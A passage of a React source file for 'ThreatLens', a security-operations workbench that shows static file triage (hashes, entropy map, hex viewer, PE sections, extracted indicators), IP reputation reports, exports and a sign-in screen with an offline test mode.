    (remember ? localStorage : sessionStorage).setItem(LS.session, JSON.stringify(s));
  } catch { /* storage blocked */ }
};
const clearSession = () => { try { localStorage.removeItem(LS.session); sessionStorage.removeItem(LS.session); } catch { /* ignore */ } };

// Offline mode keeps accounts in this browser only (salted PBKDF2). It exists for UI testing, not real security.
async function authRequest(kind, form, settings) {
  const email = form.email.trim().toLowerCase();
  if (settings.mode === 'live') {
    const body = kind === 'register' ? { name: form.name.trim(), email, password: form.password } : { email, password: form.password };
    const res = await axios.post(`${settings.apiUrl}/api/auth/${kind}`, body, { timeout: 20000 });
    const { token, user } = res.data || {};
    if (!token || !user) throw new Error('The server reply did not include a token and a user.');
    return { token, mode: 'live', user: { id: String(user.id || user._id || email), name: user.name || email, email: user.email || email } };
  }
  const users = loadLS(LS.users, []);
  if (kind === 'register') {
    if (users.some((u) => u.email === email)) throw new Error('An account with this email already exists. Sign in instead.');
    const salt = newSalt();
    const u = { id: 'u' + Date.now().toString(36) + salt.slice(0, 6), name: form.name.trim(), email, salt, hash: await hashPassword(form.password, salt), created: Date.now() };
    saveLS(LS.users, [...users, u]);
    return { token: 'offline', mode: 'offline', user: { id: u.id, name: u.name, email: u.email } };
  }
  const u = users.find((x) => x.email === email);
  const hash = u ? await hashPassword(form.password, u.salt) : null;
  if (!u || hash !== u.hash) throw new Error('Email or password is incorrect.');
  return { token: 'offline', mode: 'offline', user: { id: u.id, name: u.name, email: u.email } };
}
const authError = (e, settings) => (e.response
  ? e.response.data?.error || e.response.data?.message || `The server rejected the request (${e.response.status}).`
  : e.request ? `Could not reach ${settings.apiUrl}. Check Settings or switch to Offline test mode.` : e.message || 'Something went wrong.');

/* ───────────── exports ───────────── */
function fileMarkdown(r, d) {
  const L = (title, items) => ['', `## ${title}`, ...(items.length ? items.map((i) => `- ${i}`) : ['- None'])];
  return [
    '# ThreatLens file triage report',
    `- **Generated:** ${new Date().toISOString()}`,
    `- **File:** ${r.fileName} (${fmtSize(r.size)})`,
    `- **Verdict:** ${r.verdict} (risk score ${r.score}/100)`,
    `- **Detected type:** ${r.detected.label}`,
    `- **Extension mismatch:** ${r.extensionMismatch ? 'Yes' : 'No'}`,
    `- **Entropy:** ${r.entropy.toFixed(3)} / 8.0`,
    `- **MD5:** \`${r.hashes.md5}\``, `- **SHA-1:** \`${r.hashes.sha1}\``, `- **SHA-256:** \`${r.hashes.sha256}\``,
    `- **Analyst note:** ${r.note || 'N/A'}`,
    ...L('Findings', r.findings.map((f) => `[${f.sev}] ${f.title}${f.mitre ? ` (${f.mitre})` : ''}${f.detail ? `: ${f.detail}` : ''}`)),
    ...L('IP addresses', r.iocs.ips.map((i) => `\`${d(i.v)}\` (${i.scope})`)),
    ...L('URLs', r.iocs.urls.map((i) => `\`${d(i.v)}\``)),
    ...L('Domains', r.iocs.domains.map((i) => `\`${d(i.v)}\``)),
    ...L('Registry keys', r.iocs.registry.map((i) => `\`${i.v}\``))
  ].join('\n');
}
function ipMarkdown(r, d) {
  return [
    '# ThreatLens IP reputation report',
    `- **Generated:** ${new Date().toISOString()}`,
    `- **Data source:** ${r.simulated ? 'SIMULATED (offline test mode)' : 'Live backend'}`,
    `- **IP:** ${d(r.ipAddress)}`, `- **Verdict:** ${r.verdict}`,
    `- **Abuse confidence:** ${r.abuseConfidenceScore}%`, `- **Total reports:** ${r.totalReports}`,
    `- **Country / ISP:** ${r.countryCode} / ${r.isp}`, `- **Usage type:** ${r.usageType}`,
    `- **Tor exit node:** ${r.isTor ? 'Yes' : 'No'}`, `- **VirusTotal malicious flags:** ${r.vtMaliciousCount}`,
    `- **Categories:** ${r.categories?.join(', ') || 'None'}`, `- **Analyst note:** ${r.analystNote || 'N/A'}`
  ].join('\n');
}
function iocCsv(items) {
  const rows = [['type', 'value', 'source', 'verdict']];
  for (const it of items) {
    if (it.kind === 'ip') rows.push(['ip', it.data.ipAddress, 'ip lookup', it.verdict]);
    else {
      const h = it.data.hashes;
      rows.push(['md5', h.md5, it.title, it.verdict], ['sha256', h.sha256, it.title, it.verdict]);
      it.data.iocs.ips.forEach((x) => rows.push(['ip', x.v, it.title, it.verdict]));
      it.data.iocs.urls.forEach((x) => rows.push(['url', x.v, it.title, it.verdict]));
      it.data.iocs.domains.forEach((x) => rows.push(['domain', x.v, it.title, it.verdict]));
    }
  }
  return rows.map((r) => r.map(csvCell).join(',')).join('\n');
}
const toVaultItem = (r) => r.kind === 'file'
  ? { id: r.id, kind: 'file', ts: r.ts, title: r.fileName, verdict: r.verdict, score: r.score, sub: `${r.detected.label}, ${fmtSize(r.size)}`, data: { ...r, strings: r.strings.slice(0, 150), server: undefined } }
  : { id: r.id, kind: 'ip', ts: r.ts, title: r.ipAddress, verdict: r.verdict, score: r.abuseConfidenceScore, sub: `${r.countryCode}, ${r.isp}`, data: r };

const verdictColor = (v) => (v === 'Malicious' || v === 'High Risk' ? 'var(--red)' : v === 'Suspicious' ? 'var(--amb)' : v === 'Internal' ? 'var(--mu)' : 'var(--grn)');
const sevColor = (s) => ({ high: 'var(--red)', medium: 'var(--amb)', low: 'var(--ac)', info: 'var(--mu)' }[s]);

/* ═════════════════════ small UI pieces ═════════════════════ */
const Badge = ({ verdict }) => <span className="badge" style={{ background: verdictColor(verdict) }}>{verdict}</span>;
const Meter = ({ value, max = 100, color }) => (
  <div className="meter"><div style={{ width: `${Math.min(100, (value / max) * 100)}%`, background: color }} /></div>
);
function CopyBtn({ text, notify, label = 'Copy' }) {
  return (
    <button className="btn sm" onClick={async () => { try { await navigator.clipboard.writeText(text); notify('Copied'); } catch { notify('Copy blocked by the browser'); } }}>{label}</button>
  );
}
const KV = ({ k, children }) => (<><dt>{k}</dt><dd>{children}</dd></>);

/* ───────────── hex viewer ───────────── */
function HexView({ bytes, offset, setOffset, hl, onHit }) {
  const PAGE = 256;
  const [q, setQ] = useState('');
  const [mode, setMode] = useState('text');
  const [goto, setGoto] = useState('');
  const [msg, setMsg] = useState('');
  const page = bytes.subarray(offset, offset + PAGE);

  const find = () => {
    let pat;
    if (mode === 'hex') {
      const clean = q.replace(/\s+/g, '');
      if (!/^(?:[0-9a-fA-F]{2})+$/.test(clean)) { setMsg('Enter hex bytes, for example 4D 5A 90'); return; }
      pat = Uint8Array.from(clean.match(/../g), (h) => parseInt(h, 16));
    } else {
      if (!q) return;
      pat = Uint8Array.from(q, (c) => c.charCodeAt(0) & 255);
    }
    const scan = (from, to) => {
      for (let i = from; i <= to - pat.length; i++) {
        let ok = true;
        for (let j = 0; j < pat.length; j++) if (bytes[i + j] !== pat[j]) { ok = false; break; }
        if (ok) return i;
      }
      return -1;
    };
    let i = scan(hl ? hl.start + 1 : 0, bytes.length);
    if (i < 0) i = scan(0, bytes.length);
    if (i < 0) { setMsg('No match'); return; }
    setMsg(`Match at 0x${i.toString(16)}`);
    onHit(i, pat.length);
  };
  const go = () => {
    const n = parseInt(goto.replace(/^0x/i, ''), 16);
    if (Number.isNaN(n) || n < 0 || n >= bytes.length) { setMsg('Offset is outside the file'); return; }
    setOffset(n - (n % 16)); setMsg('');
  };

  return (
    <div>
      <div className="row wrap gap">
        <button className="btn sm" disabled={offset === 0} onClick={() => setOffset(Math.max(0, offset - PAGE))}>Previous</button>
        <button className="btn sm" disabled={offset + PAGE >= bytes.length} onClick={() => setOffset(offset + PAGE)}>Next</button>
        <input className="inp sm mono" style={{ width: 110 }} placeholder="Go to 0x…" value={goto} onChange={(e) => setGoto(e.target.value)} onKeyDown={(e) => e.key === 'Enter' && go()} aria-label="Go to hex offset" />
        <input className="inp sm mono" style={{ width: 170 }} placeholder="Find bytes or text" value={q} onChange={(e) => setQ(e.target.value)} onKeyDown={(e) => e.key === 'Enter' && find()} aria-label="Search bytes" />
        <select className="inp sm" value={mode} onChange={(e) => setMode(e.target.value)} aria-label="Search mode"><option value="text">Text</option><option value="hex">Hex</option></select>
        <button className="btn sm" onClick={find}>Find next</button>
        <span className="mu small">{msg}</span>
      </div>
      <div className="hex" role="region" aria-label="Hex dump">
        {Array.from({ length: Math.ceil(page.length / 16) }, (_, r) => {
          const base = offset + r * 16;
          const row = page.subarray(r * 16, r * 16 + 16);
          const on = (pos) => hl && pos >= hl.start && pos < hl.start + hl.len;
          return (
            <div className="hrow" key={r}>
              <span className="hoff">{base.toString(16).padStart(8, '0')}</span>
              <span className="hhex">{Array.from(row, (v, i) => <span key={i} className={on(base + i) ? 'hit' : ''}>{hex2(v)}</span>)}</span>
              <span className="hasc">{Array.from(row, (v, i) => <span key={i} className={on(base + i) ? 'hit' : ''}>{v >= 32 && v <= 126 ? String.fromCharCode(v) : '·'}</span>)}</span>
            </div>
          );
        })}
      </div>
    </div>
  );
}

/* ───────────── entropy byte map ───────────── */
function ByteMap({ rep, offset, onPick, canJump }) {
  const sel = Math.floor(offset / rep.blockSize);
  const total = rep.size || 1;
  return (
    <div>
      <div className="strip" role="group" aria-label="Entropy by file region">
        {rep.entropyBlocks.map((e, i) => (
          <button key={i} disabled={!canJump} className={i === sel ? 'cell sel' : 'cell'} style={{ background: entColor(e) }}
            title={`Offset 0x${(i * rep.blockSize).toString(16)}, entropy ${e.toFixed(2)}`} onClick={() => onPick(i * rep.blockSize)} aria-label={`Region ${i + 1}, entropy ${e.toFixed(2)}`} />
        ))}
      </div>
      {rep.pe && (
        <div className="secbar">
          {rep.pe.sections.map((s, i) => (
            <span key={i} style={{ left: `${(s.rawPtr / total) * 100}%`, width: `${Math.max(1.5, (s.rawSize / total) * 100)}%` }} title={`${s.name} at 0x${s.rawPtr.toString(16)}`}>{s.name}</span>
          ))}
        </div>
      )}
      <div className="legend small mu">
        {[['Low', '#1f6f5a'], ['Text or code', '#3aa57f'], ['Mixed', '#e0b441'], ['Dense', '#e8873f'], ['Packed or encrypted', '#ef5d5d']].map(([l, c]) => (
          <span key={l}><i style={{ background: c }} />{l}</span>
        ))}
      </div>
    </div>
  );
}

/* ───────────── IOC list ───────────── */
function IocList({ title, items, d, notify, onJump, onPivot, extra }) {
  if (!items.length) return null;
  return (
    <div className="panel inner">
      <h4>{title} <span className="cnt">{items.length}</span></h4>
      <ul className="iocs">
        {items.map((it, i) => (
          <li key={i}>
            <code className="grow" title={it.v}>{extra === 'raw' ? it.v : d(it.v)}</code>
            {it.scope && <span className="tag">{it.scope}</span>}
            {it.from && <span className="tag">from {it.from}</span>}
            {onJump && it.off != null && <button className="lnk" onClick={() => onJump(it.off, Math.min(it.v.length, 40))}>0x{it.off.toString(16)}</button>}
            {onPivot && it.scope !== 'private' && <button className="btn sm" onClick={() => onPivot(it.v)}>Check reputation</button>}
            <CopyBtn text={extra === 'raw' ? it.v : d(it.v)} notify={notify} />
          </li>
        ))}
      </ul>
    </div>
  );
}

/* ───────────── file report ───────────── */
function FileReport({ rep, bytes, d, notify, onPivot, onNote, settings, onServerScan, scanning }) {
  const [offset, setOffset] = useState(0);
  const [hl, setHl] = useState(null);
  const [sq, setSq] = useState('');
  const [senc, setSenc] = useState('all');
  const hexRef = useRef(null);

  const jump = (off, len = 0) => {
    if (!bytes) { notify('Re-upload the file to browse its bytes'); return; }
    setOffset(Math.max(0, off - (off % 16)));
    setHl(len ? { start: off, len } : null);
    hexRef.current?.scrollIntoView({ behavior: 'smooth', block: 'center' });
  };
  const strings = useMemo(() => rep.strings.filter((s) => (senc === 'all' || s.enc === senc) && (!sq || s.text.toLowerCase().includes(sq.toLowerCase()))).slice(0, 150), [rep, sq, senc]);
  const advice = rep.verdict === 'Malicious'
    ? 'Isolate any host that ran this file, block the hashes and indicators below, and detonate it in a sandbox to confirm behavior.'
    : rep.verdict === 'Suspicious'
      ? 'Review the findings, check the hashes on VirusTotal, and detonate in a sandbox before trusting it.'
      : 'No strong static indicators. That is not proof the file is safe; static analysis cannot see runtime behavior.';

  return (
    <div className="stack">
      <div className="panel">
        <div className="row between wrap gap">
          <div style={{ minWidth: 0 }}>
            <h2 className="trunc">{rep.fileName}</h2>
            <div className="mu small">{rep.detected.label}, {fmtSize(rep.size)}, analyzed {fmtTime(rep.ts)}</div>
          </div>
          <div className="row gap wrap">
            <Badge verdict={rep.verdict} />
            <CopyBtn text={rep.hashes.sha256} notify={notify} label="Copy SHA-256" />
            {rep.hashes.sha256.length === 64 && <a className="btn sm" target="_blank" rel="noreferrer" href={`https://www.virustotal.com/gui/file/${rep.hashes.sha256}`}>Open in VirusTotal</a>}
            <button className="btn sm" onClick={() => download(`ThreatLens-${rep.fileName}.md`, fileMarkdown(rep, d), 'text/markdown')}>Export .md</button>
            <button className="btn sm" onClick={() => download(`ThreatLens-${rep.fileName}.json`, JSON.stringify(rep, null, 2), 'application/json')}>Export .json</button>
          </div>
        </div>
        <div className="scorebox">
          <div className="row between small"><strong>Risk score</strong><span className="mono">{rep.score} / 100</span></div>
          <Meter value={rep.score} color={verdictColor(rep.verdict)} />
          <p className="mu small" style={{ margin: '8px 0 0' }}>{advice}</p>
        </div>
      </div>

      <div className="panel">
        <h3>Byte map</h3>
        <p className="mu small">Entropy of each region of the file. Red regions are dense and usually packed or encrypted. Select a region to open it in the hex view.</p>
        <ByteMap rep={rep} offset={offset} canJump={!!bytes} onPick={(o) => jump(o)} />
        <div ref={hexRef} style={{ marginTop: 14 }}>
          {bytes ? <HexView bytes={bytes} offset={offset} setOffset={(o) => { setOffset(o); setHl(null); }} hl={hl} onHit={(i, n) => jump(i, n)} />
            : <p className="mu">The original bytes are not kept in the vault. Upload the file again to use the hex view.</p>}
        </div>
      </div>

      <div className="grid2">
        <div className="panel">
          <h3>File facts</h3>
          <dl className="kv">
            <KV k="Detected type">{rep.detected.label}</KV>
            <KV k="Magic bytes"><code>{rep.magicHex}</code></KV>
            <KV k="Extension spoofed"><b style={{ color: rep.extensionMismatch ? 'var(--red)' : 'var(--grn)' }}>{rep.extensionMismatch ? 'Yes, content differs from the name' : 'No'}</b></KV>
            <KV k="Double extension"><b style={{ color: rep.doubleExtension ? 'var(--red)' : 'var(--grn)' }}>{rep.doubleExtension ? 'Yes' : 'No'}</b></KV>
            <KV k="Entropy"><span className="mono">{rep.entropy.toFixed(3)} / 8.0</span></KV>
            <KV k="Strings found">{rep.stringCount}</KV>
          </dl>
        </div>
        <div className="panel">
          <h3>Hashes</h3>
          <dl className="kv wrapv">
            <KV k="MD5"><code>{rep.hashes.md5}</code> <CopyBtn text={rep.hashes.md5} notify={notify} /></KV>
            <KV k="SHA-1"><code>{rep.hashes.sha1}</code> <CopyBtn text={rep.hashes.sha1} notify={notify} /></KV>
            <KV k="SHA-256"><code>{rep.hashes.sha256}</code> <CopyBtn text={rep.hashes.sha256} notify={notify} /></KV>
          </dl>
        </div>
      </div>

      {rep.pe && (
        <div className="panel">
          <h3>Windows PE structure</h3>
          <dl className="kv cols">
            <KV k="Format">{rep.pe.format}{rep.pe.isDll ? ', DLL' : ''}</KV>
            <KV k="Architecture">{rep.pe.machine}</KV>
            <KV k="Subsystem">{rep.pe.subsystem}</KV>
            <KV k="Compile timestamp"><span className="mono">{rep.pe.timestamp}</span></KV>
            <KV k="Entry point"><span className="mono">{rep.pe.entryPoint}</span></KV>
            <KV k="Overlay data">{rep.pe.overlay ? fmtSize(rep.pe.overlay) : 'None'}</KV>
          </dl>
          <div className="scroll">
            <table className="tbl">
              <thead><tr><th>Section</th><th>Raw offset</th><th>Raw size</th><th>Virtual size</th><th>Permissions</th><th>Entropy</th></tr></thead>
              <tbody>
                {rep.pe.sections.map((s, i) => (
                  <tr key={i}>
                    <td className="mono">{s.name || '(unnamed)'}</td>
                    <td className="mono">{bytes ? <button className="lnk" onClick={() => jump(s.rawPtr)}>0x{s.rawPtr.toString(16)}</button> : `0x${s.rawPtr.toString(16)}`}</td>
                    <td>{fmtSize(s.rawSize)}</td><td>{fmtSize(s.vsize)}</td>
                    <td className="mono" style={{ color: s.write && s.exec ? 'var(--red)' : undefined }}>{s.read ? 'R' : '-'}{s.write ? 'W' : '-'}{s.exec ? 'X' : '-'}</td>
                    <td><span className="mono" style={{ color: entColor(s.entropy) }}>{s.entropy.toFixed(2)}</span></td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </div>
      )}

      <div className="panel">
        <h3>Findings <span className="cnt">{rep.findings.length}</span></h3>
        {rep.findings.length === 0 && <p className="mu">No detection rules matched.</p>}
        <ul className="finds">
          {rep.findings.map((f, i) => (
            <li key={i} style={{ borderLeftColor: sevColor(f.sev) }}>
              <div className="row between gap wrap">
                <strong>{f.title}</strong>
                <span className="row gap small">
                  <span style={{ color: sevColor(f.sev) }}>{f.sev}</span>
                  {f.mitre && <span className="tag">{f.mitre}</span>}
                  {f.decoded && <span className="tag">found in decoded text</span>}
                  {f.off != null && <button className="lnk" onClick={() => jump(f.off, Math.min((f.evidence || '').length, 24))}>0x{f.off.toString(16)}</button>}
                </span>
              </div>
              {f.detail && <div className="mu small">{f.detail}</div>}
              {f.evidence && <code className="evid">{f.evidence}</code>}
            </li>
          ))}
        </ul>
      </div>

      <div className="grid2">
        <IocList title="IP addresses" items={rep.iocs.ips} d={d} notify={notify} onJump={jump} onPivot={onPivot} />
        <IocList title="URLs" items={rep.iocs.urls} d={d} notify={notify} onJump={jump} />
        <IocList title="Domains" items={rep.iocs.domains} d={d} notify={notify} onJump={jump} />
        <IocList title="Email addresses" items={rep.iocs.emails} d={d} notify={notify} onJump={jump} />
        <IocList title="Registry keys" items={rep.iocs.registry} d={d} notify={notify} onJump={jump} extra="raw" />
        <IocList title="File paths" items={rep.iocs.paths} d={d} notify={notify} onJump={jump} extra="raw" />
        <IocList title="Decoded Base64 content" items={rep.iocs.decoded} d={d} notify={notify} onJump={jump} extra="raw" />
      </div>

      <div className="panel">
        <div className="row between wrap gap">
          <h3 style={{ margin: 0 }}>Strings <span className="cnt">{rep.stringCount}</span></h3>
          <div className="row gap">
            <input className="inp sm" placeholder="Filter strings" value={sq} onChange={(e) => setSq(e.target.value)} aria-label="Filter strings" />
            <select className="inp sm" value={senc} onChange={(e) => setSenc(e.target.value)} aria-label="String encoding"><option value="all">All encodings</option><option value="ascii">ASCII</option><option value="utf16">UTF-16</option></select>
          </div>
        </div>
        <div className="strings">
          {strings.length === 0 && <p className="mu">No strings match.</p>}
          {strings.map((s, i) => (
            <div key={i} className="srow"><button className="lnk mono" onClick={() => jump(s.off, Math.min(s.text.length, 40))}>0x{s.off.toString(16)}</button><span className="tag">{s.enc}</span><code>{s.text}</code></div>
          ))}
        </div>
      </div>

      <div className="panel">
        <h3>Analyst note</h3>
        <textarea className="inp" rows={3} placeholder="Where was this file found? Who reported it? What did you do with it?" value={rep.note} onChange={(e) => onNote(e.target.value)} />
      </div>

      {settings.mode === 'live' && (
        <div className="panel">
          <div className="row between wrap gap">
            <div><h3 style={{ margin: 0 }}>Server enrichment</h3><p className="mu small" style={{ margin: '4px 0 0' }}>Uploads this file to {settings.apiUrl} for VirusTotal and server-side checks.</p></div>
            <button className="btn pri" disabled={scanning || !bytes} onClick={onServerScan}>{scanning ? 'Scanning…' : 'Send to server'}</button>
          </div>
          {rep.server && (
            <div style={{ marginTop: 12 }}>
              {rep.server.vtStats && <p>VirusTotal: <b style={{ color: rep.server.vtStats.malicious ? 'var(--red)' : 'var(--grn)' }}>{rep.server.vtStats.malicious || 0} engines flagged this file</b></p>}
              <pre className="code">{JSON.stringify(rep.server, null, 2)}</pre>
            </div>
          )}
        </div>
      )}
    </div>
  );
}

/* ───────────── IP report ───────────── */
function IpReport({ r, d, notify }) {
  const action = r.verdict === 'Malicious' ? 'Block at the perimeter and search firewall, proxy and DNS logs for this address over the last 30 days.'
    : r.verdict === 'Suspicious' ? 'Monitor and review recent connections from your network to this address before deciding to block.'
      : r.verdict === 'Internal' ? 'This is a private address. Look it up in your asset inventory or DHCP records instead.'
        : 'No notable abuse history. Check surrounding context before dismissing.';
  return (
    <div className="panel">
      {r.simulated && <div className="note">Simulated data. This result is generated locally so you can test the interface. Switch to Live server in Settings to query real threat feeds.</div>}
      <div className="row between wrap gap">
        <h2 className="mono" style={{ margin: 0 }}>{d(r.ipAddress)}</h2>
        <div className="row gap wrap">
          <Badge verdict={r.verdict} />
          <CopyBtn text={d(r.ipAddress)} notify={notify} />
          <button className="btn sm" onClick={() => download(`ThreatLens-IP-${r.ipAddress}.md`, ipMarkdown(r, d), 'text/markdown')}>Export .md</button>
        </div>
      </div>
      <div className="scorebox">
        <div className="row between small"><strong>Abuse confidence</strong><span className="mono">{r.abuseConfidenceScore}%</span></div>
        <Meter value={r.abuseConfidenceScore} color={verdictColor(r.verdict)} />
      </div>
      <dl className="kv cols" style={{ marginTop: 14 }}>
        <KV k="Country">{r.countryCode}</KV>
        <KV k="Provider">{r.isp}</KV>
        <KV k="Usage type">{r.usageType}</KV>
        <KV k="Tor exit node">{r.isTor ? 'Yes' : 'No'}</KV>
        <KV k="Abuse reports">{r.totalReports}</KV>
        <KV k="VirusTotal flags">{r.vtMaliciousCount}</KV>
        <KV k="Last reported">{r.lastReportedAt ? fmtTime(r.lastReportedAt) : 'Never'}</KV>
        <KV k="Address scope">{r.scope}</KV>
      </dl>
      {r.categories?.length > 0 && <div className="row gap wrap" style={{ marginTop: 10 }}>{r.categories.map((c) => <span key={c} className="tag big">{c}</span>)}</div>}
      {r.analystNote && <p><strong>Analyst note:</strong> {r.analystNote}</p>}
      <p className="mu small" style={{ marginBottom: 0 }}>{action}</p>
    </div>
  );
}

/* ───────────── sign in / register screen ───────────── */
function AuthScreen({ settings, notice, onAuth, onSettings }) {
  const [mode, setMode] = useState('login');
  const [f, setF] = useState({ name: '', email: '', password: '', confirm: '' });
  const [show, setShow] = useState(false);
  const [remember, setRemember] = useState(true);
  const [err, setErr] = useState('');
  const [busy, setBusy] = useState(false);
  const set = (k) => (e) => setF({ ...f, [k]: e.target.value });
  const reg = mode === 'register';
  const strength = pwStrength(f.password);

  const submit = async (e) => {
    e.preventDefault();
    setErr('');
    if (reg && !f.name.trim()) return setErr('Enter your name.');
    if (!EMAIL_RE.test(f.email.trim())) return setErr('Enter a valid email address.');
    if (reg) {
      if (f.password.length < 8) return setErr('Use at least 8 characters for the password.');
      if (f.password !== f.confirm) return setErr('The passwords do not match.');
    } else if (!f.password) return setErr('Enter your password.');
    setBusy(true);
    try { onAuth(await authRequest(mode, f, settings), remember); }
    catch (ex) { setErr(authError(ex, settings)); }
    finally { setBusy(false); }
  };

  return (
    <div className="auth panel">
      <div className="row between">
        <div><h1>ThreatLens</h1><div className="mu small">SOC workbench</div></div>
        <button className="btn sm" type="button" onClick={onSettings}>Settings</button>
      </div>
      <div className="seg" role="tablist">
        <button role="tab" aria-selected={!reg} className={!reg ? 'on' : ''} onClick={() => { setMode('login'); setErr(''); }}>Sign in</button>
        <button role="tab" aria-selected={reg} className={reg ? 'on' : ''} onClick={() => { setMode('register'); setErr(''); }}>Create account</button>
      </div>
      {notice && !err && <div className="note">{notice}</div>}
      {err && <div className="alert" role="alert">{err}</div>}
      <form onSubmit={submit} noValidate>
        {reg && (<div className="field"><label htmlFor="a-name">Name</label><input id="a-name" className="inp" autoComplete="name" value={f.name} onChange={set('name')} /></div>)}
        <div className="field"><label htmlFor="a-email">Email</label><input id="a-email" className="inp" type="email" autoComplete="username" value={f.email} onChange={set('email')} /></div>
        <div className="field">
          <label htmlFor="a-pw">Password</label>
          <input id="a-pw" className="inp" type={show ? 'text' : 'password'} autoComplete={reg ? 'new-password' : 'current-password'} value={f.password} onChange={set('password')} />
          {reg && f.password && (
            <div className="row gap" style={{ marginTop: 6 }}><Meter value={strength + 1} max={5} color={STRENGTH_COLOR[strength]} /><span className="small mu" style={{ minWidth: 60 }}>{STRENGTH[strength]}</span></div>
          )}
        </div>
        {reg && (<div className="field"><label htmlFor="a-pw2">Confirm password</label><input id="a-pw2" className="inp" type={show ? 'text' : 'password'} autoComplete="new-password" value={f.confirm} onChange={set('confirm')} /></div>)}
        <div className="row between wrap gap small" style={{ marginBottom: 14 }}>
          <label className="row gap" style={{ cursor: 'pointer' }}><input type="checkbox" checked={show} onChange={(e) => setShow(e.target.checked)} /> Show password</label>
          <label className="row gap" style={{ cursor: 'pointer' }}><input type="checkbox" checked={remember} onChange={(e) => setRemember(e.target.checked)} /> Keep me signed in</label>
        </div>
        <button className="btn pri" style={{ width: '100%', padding: '10px' }} disabled={busy}>{busy ? (reg ? 'Creating account…' : 'Signing in…') : reg ? 'Create account' : 'Sign in'}</button>
      </form>
      <p className="small mu" style={{ margin: '14px 0 0' }}>
        {settings.mode === 'live'
          ? `Signing in with the server at ${settings.apiUrl}.`
          : 'Offline test mode: accounts are stored in this browser only and are meant for testing the interface.'}
      </p>
    </div>
  );
}

/* ═════════════════════ main app ═════════════════════ */
export default function App() {
  const [settings, setSettings] = useState(() => ({ mode: 'offline', apiUrl: DEFAULT_API, defang: false, ...loadLS(LS.settings, {}) }));
  const [tab, setTab] = useState('file');
  const [current, setCurrent] = useState(null);
  const [session, setSession] = useState(loadSession);
  const [authNotice, setAuthNotice] = useState('');
  const [vault, setVault] = useState(() => { const s = loadSession(); return s ? loadLS(vaultKey(s.user.id), []) : []; });
  const [busy, setBusy] = useState('');
  const [scanning, setScanning] = useState(false);
  const [err, setErr] = useState('');
  const [toast, setToast] = useState('');
  const [drag, setDrag] = useState(false);
  const [showSettings, setShowSettings] = useState(false);
  const [conn, setConn] = useState('');
  const [ipText, setIpText] = useState('');
  const [ipNote, setIpNote] = useState('');
  const [ipItems, setIpItems] = useState([]);
  const [ipSel, setIpSel] = useState(null);
  const [vq, setVq] = useState('');
  const [vkind, setVkind] = useState('all');
  const inp = useRef(null);
  const timer = useRef(null);

  useEffect(() => saveLS(LS.settings, settings), [settings]);
  useEffect(() => { if (session) saveLS(vaultKey(session.user.id), vault); }, [vault, session]);
  const sessionRef = useRef(session);
  sessionRef.current = session;

  const d = (s) => (settings.defang ? defang(String(s)) : String(s));
  const notify = (m) => { setToast(m); clearTimeout(timer.current); timer.current = setTimeout(() => setToast(''), 2000); };
  const logout = (msg = 'You are signed out.') => {
    const s = sessionRef.current;
    if (s?.mode === 'live') axios.post(`${settings.apiUrl}/api/auth/logout`, {}, { headers: { Authorization: `Bearer ${s.token}` }, timeout: 5000 }).catch(() => {});
    clearSession();
    setSession(null); setVault([]); setCurrent(null); setIpItems([]); setIpSel(null); setIpText(''); setIpNote('');
    setErr(''); setBusy(''); setShowSettings(false); setTab('file'); setAuthNotice(msg);
  };
  const handleAuth = (s, remember) => {
    storeSession(s, remember);
    setVault(loadLS(vaultKey(s.user.id), []));
    setSession(s); setAuthNotice(''); setTab('file'); setErr('');
  };
  const changeMode = (mode) => {
    setSettings({ ...settings, mode });
    if (session && session.mode !== mode) logout('You were signed out because the data source changed. Sign in again.');
  };
  useEffect(() => {
    if (session?.mode === 'live' && session.token) axios.defaults.headers.common.Authorization = `Bearer ${session.token}`;
    else delete axios.defaults.headers.common.Authorization;
  }, [session]);
  useEffect(() => {
    const id = axios.interceptors.response.use((r) => r, (e) => {
      if (e.response?.status === 401 && sessionRef.current?.mode === 'live' && !String(e.config?.url).includes('/api/auth/')) logout('Your session expired. Sign in again.');
      return Promise.reject(e);
    });
    return () => axios.interceptors.response.eject(id);
  }, []); // eslint-disable-line react-hooks/exhaustive-deps

  const addVault = (r) => { const it = toVaultItem(r); setVault((v) => [it, ...v.filter((x) => x.id !== it.id)].slice(0, 200)); };

  const onFile = async (file) => {
    if (!file) return;
    setErr(''); setBusy(`Analyzing ${file.name}…`);
    try {
      const { report, bytes } = await analyzeFile(file);
      setCurrent({ report, bytes });
      addVault(report);
    } catch (e) { setErr(e.message || 'Analysis failed'); }
    finally { setBusy(''); }
  };
  const loadDemo = (kind) => {
    setTab('file');
    onFile(kind === 'pe'
      ? new File([buildDemoPE()], 'invoice_2026_urgent.pdf.exe', { type: 'application/x-msdownload' })
      : new File([buildDemoScript()], 'readme.pdf.js', { type: 'text/javascript' }));
  };

  const setNote = (note) => {
    setCurrent((c) => ({ ...c, report: { ...c.report, note } }));
    setVault((v) => v.map((x) => (x.id === current.report.id ? { ...x, data: { ...x.data, note } } : x)));
  };

  const serverScan = async () => {
    if (!current?.bytes) return;
    setScanning(true); setErr('');
    try {
      const fd = new FormData();
      fd.append('sample', new File([current.bytes], current.report.fileName));
      const res = await axios.post(`${settings.apiUrl}/api/analyze/file`, fd, { timeout: 120000 });
      setCurrent((c) => ({ ...c, report: { ...c.report, server: res.data } }));
      notify('Server scan complete');
    } catch (e) { setErr(e.response?.data?.error || `Could not reach ${settings.apiUrl}. Check Settings and that your backend is running.`); }
    finally { setScanning(false); }
  };

  const runIps = async (list, note = ipNote) => {
    const valid = uniq(list.map((s) => s.trim()).filter(Boolean));
    const bad = valid.filter((s) => !isIp(s));
    const good = valid.filter(isIp);
    if (!good.length) { setErr(bad.length ? `Not a valid IP address: ${bad.join(', ')}` : 'Enter at least one IP address.'); return; }
    setErr(bad.length ? `Skipped invalid entries: ${bad.join(', ')}` : '');
    setBusy(`Checking ${good.length} address${good.length > 1 ? 'es' : ''}…`);
    try {
      for (const ip of good) {
        const r = await lookupIp(ip, note, settings);
        setIpItems((items) => [r, ...items.filter((x) => x.ipAddress !== ip)]);
        setIpSel(ip);
        addVault(r);
      }
    } catch (e) { setErr(e.response?.data?.error || `Lookup failed. Could not reach ${settings.apiUrl}. Check Settings or switch to Offline test mode.`); }
    finally { setBusy(''); }
  };
  const pivot = (ip) => { setIpText(ip); setTab('ip'); runIps([ip]); };

  const testConn = async () => {
    setConn('Testing…');
    try { await axios.get(`${settings.apiUrl}/api/analyze/history`, { timeout: 6000 }); setConn('Connected'); }
    catch { setConn('Could not connect. Is the backend running and CORS enabled?'); }
  };

